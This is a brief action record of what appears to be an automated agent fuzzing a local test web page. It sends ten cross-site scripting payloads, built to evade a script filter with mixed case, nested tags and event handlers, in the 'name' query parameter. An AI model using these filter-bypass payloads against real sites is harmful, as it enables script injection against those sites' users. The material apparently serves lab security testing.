# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":1600,"max-requests":10,"query":{"name":"{{params(p)}}"},"timeout":10,"url":"http://127.0.0.1:32973/page","variables":{"p":["\u003cSCRIPT\u003ealert('XSS')\u003c/SCRIPT\u003e","\u003cScRiPt\u003ealert('XSS')\u003c/ScRiPt\u003e","\u003cscript \u003ealert('XSS')\u003c/script \u003e","\u003cscr\u003cscript\u003eipt\u003ealert('XSS')\u003c/script\u003e","\u003cimg src=1 onerror=alert('XSS')\u003e","\u003cbody onload=alert('XSS')\u003e","\u003csvg/onload=alert('XSS')\u003e","\u003cdetails open ontoggle=alert('XSS')\u003e","\u003ca href=\"javascript:alert('XSS')\"\u003ey\u003c/a\u003e","\u003cimg src=x OnErRoR=alert('XSS')\u003e"]}},"identifier":"bypass_script_filter_batch"}
```

